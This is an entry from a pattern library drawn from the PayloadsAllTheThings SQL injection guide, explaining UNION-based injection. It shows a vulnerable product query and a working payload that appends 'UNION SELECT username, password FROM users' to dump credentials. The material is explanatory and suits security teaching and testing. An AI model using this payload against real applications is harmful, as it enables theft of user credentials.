---
id: patt-sql-injection-union-based-injection
name: SQL Injection — UNION Based Injection
description: In a standard SQL query, data is retrieved from one table. The `UNION` operator allows multiple `SELECT` statements to be combined. If an application is vulnera
tags: [web, payloadsallthethings, sqli, sql-injection]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:SQL Injection/README.md
---

## UNION Based Injection

In a standard SQL query, data is retrieved from one table. The `UNION` operator allows multiple `SELECT` statements to be combined. If an application is vulnerable to SQL injection, an attacker can inject a crafted SQL query that appends a `UNION` statement to the original query.

Let's assume a vulnerable web application retrieves product details based on a product ID from a database:

```sql
SELECT product_name, product_price FROM products WHERE product_id = 'input_id';
```

An attacker could modify the `input_id` to include the data from another table like `users`.

```SQL
1' UNION SELECT username, password FROM users --
```

After submitting our payload, the query become the following SQL:

```SQL
SELECT product_name, product_price FROM products WHERE product_id = '1' UNION SELECT username, password FROM users --';
```

:warning: The 2 SELECT clauses must have the same number of columns.
